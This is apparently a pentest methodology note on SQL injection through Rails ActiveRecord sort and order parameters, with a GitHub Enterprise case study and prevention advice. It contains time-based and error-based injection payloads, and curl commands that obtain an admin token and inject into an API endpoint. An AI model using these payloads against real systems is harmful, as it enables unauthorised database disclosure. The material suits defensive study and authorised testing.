# Rails ActiveRecord SQL Injection Methodology

This document outlines the methodology for testing Rails ActiveRecord SQL injection vulnerabilities, based on the GitHub Enterprise SQL Injection vulnerability discovered by Orange Tsai (2017).

## Overview

Rails ActiveRecord provides built-in protection against SQL injection through parameterized queries. However, certain methods and patterns can still lead to SQL injection if user input is directly interpolated into SQL strings.

## Common Vulnerable Patterns

### 1. Unsafe `order()` Method

**Vulnerable Code:**
```ruby
scope :sorted_by, -> (order, direction = nil) {
  direction = "DESC" == "#{direction}".upcase ? "DESC" : "ASC"
  .order([order, direction].join(" "))  # VULNERABLE: order is user-controlled
}
```

**Safe Code:**
```ruby
scope :sorted_by, -> (order, direction = nil) {
  direction = "DESC" == "#{direction}".upcase ? "DESC" : "ASC"
  # Whitelist allowed columns
  allowed_columns = ['id', 'name', 'created_at']
  order_column = allowed_columns.include?(order) ? order : 'id'
  .order("#{order_column} #{direction}")
}
```

### 2. String Interpolation in SQL

**Vulnerable Code:**
```ruby
User.where("name = '#{params[:name]}'")  # VULNERABLE
```

**Safe Code:**
```ruby
User.where("name = ?", params[:name])  # SAFE: parameterized
User.where(name: params[:name])  # SAFE: hash syntax
```

### 3. Unsafe `find_by_sql()`

**Vulnerable Code:**
```ruby
User.find_by_sql("SELECT * FROM users WHERE name = '#{params[:name]}'")  # VULNERABLE
```

**Safe Code:**
```ruby
User.find_by_sql(["SELECT * FROM users WHERE name = ?", params[:name]])  # SAFE
```

## Testing Methodology

### Step 1: Identify Potential Endpoints

Look for API endpoints that accept:
- `sort` parameter
- `order` parameter
- `order_by` parameter
- `sort_by` parameter
- `direction` parameter

Common patterns:
- `/api/v3/organizations/{id}/pre-receive-hooks?sort=...`
- `/api/v3/users?sort=...`
- `/api/v3/repos?order=...`

### Step 2: Test Basic Injection

**Test Payload:**
```
sort=id,(select 1)
```

**Expected Behavior:**
- If vulnerable: Query executes, may return error or delay
- If safe: Query fails or returns normal response

### Step 3: Test Time-Based Blind SQL Injection

**Test Payload:**
```
sort=id,if(user()='root@localhost',sleep(5),user())
```

**Expected Behavior:**
- If vulnerable: Response delayed by ~5 seconds
- If safe: Normal response time

### Step 4: Test Error-Based SQL Injection

**Test Payload:**
```
sort=id,extractvalue(1,concat(0x7e,version(),0x7e))
```

**Expected Behavior:**
- If vulnerable: Error message contains database version
- If safe: Normal error or no error

### Step 5: Test Information Disclosure

**Test Payload:**
```
sort=id,(select 1 from information_schema.tables limit 1,1)
```

**Expected Behavior:**
- If vulnerable: May return error or delay indicating table access
- If safe: Normal response

## GitHub Enterprise Case Study

### Vulnerability Location

**File:** `/data/github/current/app/model/pre_receive_hook_target.rb`

**Vulnerable Code:**
```ruby
scope :sorted_by, -> (order, direction = nil) {
  direction = "DESC" == "#{direction}".upcase ? "DESC" : "ASC"
  select(<<-SQL)
    #{table_name}.*,
    CASE hookable_type
      WHEN 'global'     THEN 0
      WHEN 'User'       THEN 1
      WHEN 'Repository' THEN 2
    END AS priority
  SQL
    .joins("JOIN pre_receive_hooks hook ON hook_id = hook.id")
    .readonly(false)
    .order([order, direction].join(" "))  # VULNERABLE
}
```

**Called By:**
```ruby
# /data/github/current/app/api/org_pre_receive_hooks.rb
def sort(scope)
  scope.sorted_by("hook.#{params[:sort] || "id"}", params[:direction] || "asc")
end
```

### Exploitation

**1. Obtain Access Token:**
```bash
curl -k -u 'username:password' \
  'https://target/api/v3/authorizations' \
  -d '{"scopes":"admin:pre_receive_hook","note":"test"}'
```

**2. Test Time-Based Injection:**
```bash
curl -k -H 'Accept:application/vnd.github.eye-scream-preview' \
  'https://target/api/v3/organizations/1/pre-receive-hooks?access_token=TOKEN&sort=id,if(user()="github@localhost",sleep(5),user())'
```

**3. Test Error-Based Injection:**
```bash
curl -k -H 'Accept:application/vnd.github.eye-scream-preview' \
  'https://target/api/v3/organizations/1/pre-receive-hooks?access_token=TOKEN&sort=id,extractvalue(1,concat(0x7e,version(),0x7e))'
```

## Detection Patterns

### Indicators of Vulnerability

1. **Time Delays**: Response takes significantly longer than normal
2. **Error Messages**: SQL syntax errors or database errors in response
3. **Status Codes**: 500 Internal Server Error (may indicate SQL error)
4. **Response Content**: Database-related strings in error messages

### Safe vs Vulnerable Responses

**Safe Response:**
- Status: 200 OK
- Response time: Normal (< 1 second)
- Content: Expected JSON/data
- No SQL errors

**Vulnerable Response:**
- Status: 500 or delayed response
- Response time: Delayed (if time-based payload)
- Content: SQL error messages
- Database information leaked

## Prevention

### Best Practices

1. **Use Parameterized Queries:**
   ```ruby
   # BAD
   User.where("name = '#{params[:name]}'")
   
   # GOOD
   User.where("name = ?", params[:name])
   User.where(name: params[:name])
   ```

2. **Whitelist Allowed Columns:**
   ```ruby
   ALLOWED_SORT_COLUMNS = ['id', 'name', 'created_at']
   
   def sort_column
     ALLOWED_SORT_COLUMNS.include?(params[:sort]) ? params[:sort] : 'id'
   end
   ```

3. **Use ActiveRecord Methods:**
   ```ruby
   # BAD
   User.find_by_sql("SELECT * FROM users WHERE name = '#{name}'")
   
   # GOOD
   User.where(name: name)
   ```

4. **Validate Input:**
   ```ruby
   def sanitize_sort_param(param)
     # Only allow alphanumeric and underscore
     param.to_s.match?(/\A[a-zA-Z0-9_]+\z/) ? param : 'id'
   end
   ```

## References

- **GitHub Enterprise SQL Injection**: Orange Tsai (2017)
  - https://blog.orange.tw/2017/01/github-enterprise-sql-injection.html
- **Rails SQL Injection**: https://rails-sqli.org/
- **OWASP SQL Injection**: https://owasp.org/www-community/attacks/SQL_Injection
- **Rails Security Guide**: https://guides.rubyonrails.org/security.html

## Tools

**⚠️ Our Testing Approach:**
- **Manual curl commands**: Individual, controlled requests with handcrafted payloads
- **Manual response analysis**: Review each response file manually
- **No automated scanners**: SQLMap, Burp Active Scanner, and similar tools are NOT used

**Reference Tools (NOT used in our testing):**
- SQLMap: Automated SQL injection tool (limited Rails support) - **NOT USED**
- Burp Suite Active Scanner: Automated vulnerability scanner - **NOT USED**
- Burp Suite Manual Testing: Can be used for manual payload crafting, but we use curl instead
- **Custom Scripts**: Rails-specific testing scripts

## Notes

- Rails ActiveRecord provides good protection, but misuse can still lead to vulnerabilities
- Always test API endpoints that accept user-controlled sort/order parameters
- Time-based testing is often the most reliable detection method
- Error-based testing can provide faster results but may be blocked by error handling

